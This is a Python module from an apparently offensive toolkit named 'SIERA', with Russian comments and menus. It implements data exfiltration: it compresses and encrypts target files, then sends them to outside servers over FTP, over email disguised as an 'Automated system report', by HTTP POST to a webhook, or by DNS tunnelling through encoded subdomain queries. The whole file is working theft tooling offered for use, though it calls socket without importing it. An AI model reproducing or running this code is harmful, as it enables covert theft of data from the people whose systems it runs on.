# modules/data_exfiltration.py
import os
import ftplib
import smtplib
import requests
import base64
import zipfile
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
from cryptography.fernet import Fernet
from colorama import Fore, Style

class DataExfiltration:
    def __init__(self):
        self.encryption_key = Fernet.generate_key()
        self.fernet = Fernet(self.encryption_key)
        
    def compress_and_encrypt(self, filepath):
        """Сжатие и шифрование файла"""
        # Создание ZIP архива
        zip_path = filepath + '.zip'
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
            if os.path.isdir(filepath):
                for root, dirs, files in os.walk(filepath):
                    for file in files:
                        zipf.write(os.path.join(root, file))
            else:
                zipf.write(filepath)
        
        # Шифрование архива
        with open(zip_path, 'rb') as f:
            data = f.read()
            
        encrypted = self.fernet.encrypt(data)
        
        encrypted_path = zip_path + '.encrypted'
        with open(encrypted_path, 'wb') as f:
            f.write(encrypted)
            
        os.remove(zip_path)
        return encrypted_path

    def exfil_ftp(self, filepath, ftp_server, username, password):
        """Экфильтрация через FTP"""
        print(f"{Fore.YELLOW}[+] Отправка через FTP...{Style.RESET_ALL}")
        
        try:
            encrypted_file = self.compress_and_encrypt(filepath)
            
            ftp = ftplib.FTP(ftp_server)
            ftp.login(username, password)
            
            with open(encrypted_file, 'rb') as f:
                ftp.storbinary(f'STOR {os.path.basename(encrypted_file)}', f)
                
            ftp.quit()
            os.remove(encrypted_file)
            
            print(f"{Fore.GREEN}[+] Данные отправлены через FTP{Style.RESET_ALL}")
        except Exception as e:
            print(f"{Fore.RED}[-] Ошибка FTP: {e}{Style.RESET_ALL}")

    def exfil_email(self, filepath, smtp_server, port, username, password, recipient):
        """Экфильтрация через Email"""
        print(f"{Fore.YELLOW}[+] Отправка через Email...{Style.RESET_ALL}")
        
        try:
            encrypted_file = self.compress_and_encrypt(filepath)
            
            msg = MIMEMultipart()
            msg['From'] = username
            msg['To'] = recipient
            msg['Subject'] = 'System Report'
            
            body = "Automated system report"
            msg.attach(MIMEText(body, 'plain'))
            
            with open(encrypted_file, "rb") as attachment:
                part = MIMEBase('application', 'octet-stream')
                part.set_payload(attachment.read())
                
            encoders.encode_base64(part)
            part.add_header(
                'Content-Disposition',
                f'attachment; filename= {os.path.basename(encrypted_file)}'
            )
            msg.attach(part)
            
            server = smtplib.SMTP(smtp_server, port)
            server.starttls()
            server.login(username, password)
            server.send_message(msg)
            server.quit()
            
            os.remove(encrypted_file)
            print(f"{Fore.GREEN}[+] Данные отправлены через Email{Style.RESET_ALL}")
        except Exception as e:
            print(f"{Fore.RED}[-] Ошибка Email: {e}{Style.RESET_ALL}")

    def exfil_http(self, filepath, webhook_url):
        """Экфильтрация через HTTP"""
        print(f"{Fore.YELLOW}[+] Отправка через HTTP...{Style.RESET_ALL}")
        
        try:
            encrypted_file = self.compress_and_encrypt(filepath)
            
            with open(encrypted_file, 'rb') as f:
                files = {'file': f}
                response = requests.post(webhook_url, files=files)
                
            if response.status_code == 200:
                print(f"{Fore.GREEN}[+] Данные отправлены через HTTP{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}[-] Ошибка HTTP: {response.status_code}{Style.RESET_ALL}")
                
            os.remove(encrypted_file)
        except Exception as e:
            print(f"{Fore.RED}[-] Ошибка HTTP: {e}{Style.RESET_ALL}")

    def exfil_dns(self, data, domain):
        """Экфильтрация через DNS туннелирование"""
        print(f"{Fore.YELLOW}[+] DNS туннелирование...{Style.RESET_ALL}")
        
        # Кодирование данных в base32 для DNS
        encoded = base64.b32encode(data.encode()).decode().lower()
        
        # Разделение на поддомены (ограничение DNS в 253 байта)
        chunk_size = 50
        chunks = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]
        
        for i, chunk in enumerate(chunks):
            subdomain = f"{chunk}.{domain}"
            try:
                socket.gethostbyname(subdomain)
                print(f"{Fore.GREEN}[+] Отправлен чанк {i+1}/{len(chunks)}{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[-] Ошибка отправки чанка {i+1}{Style.RESET_ALL}")

    def exfiltration_menu(self):
        """Меню экфильтрации"""
        while True:
            print(f'''
{Fore.MAGENTA}ЭКФИЛЬТРАЦИЯ ДАННЫХ SIERA{Style.RESET_ALL}

{Fore.GREEN}[01]{Style.RESET_ALL} FTP экфильтрация
{Fore.GREEN}[02]{Style.RESET_ALL} Email экфильтрация
{Fore.GREEN}[03]{Style.RESET_ALL} HTTP экфильтрация
{Fore.GREEN}[04]{Style.RESET_ALL} DNS туннелирование
{Fore.GREEN}[05]{Style.RESET_ALL} Многоканальная экфильтрация

{Fore.RED}[00]{Style.RESET_ALL} Назад
            ''')
            
            choice = input(f"{Fore.CYAN}Выберите метод:{Style.RESET_ALL} ")
            
            if choice == '01':
                filepath = input("Путь к файлу: ")
                server = input("FTP сервер: ")
                user = input("Имя пользователя: ")
                password = input("Пароль: ")
                self.exfil_ftp(filepath, server, user, password)
                input("Нажмите Enter...")
                
            elif choice == '02':
                filepath = input("Путь к файлу: ")
                server = input("SMTP сервер: ")
                port = int(input("Порт: "))
                user = input("Email: ")
                password = input("Пароль: ")
                recipient = input("Получатель: ")
                self.exfil_email(filepath, server, port, user, password, recipient)
                input("Нажмите Enter...")
                
            elif choice == '03':
                filepath = input("Путь к файлу: ")
                webhook = input("Webhook URL: ")
                self.exfil_http(filepath, webhook)
                input("Нажмите Enter...")
                
            elif choice == '00':
                break
            else:
                print(f"{Fore.RED}Неверный выбор!{Style.RESET_ALL}")
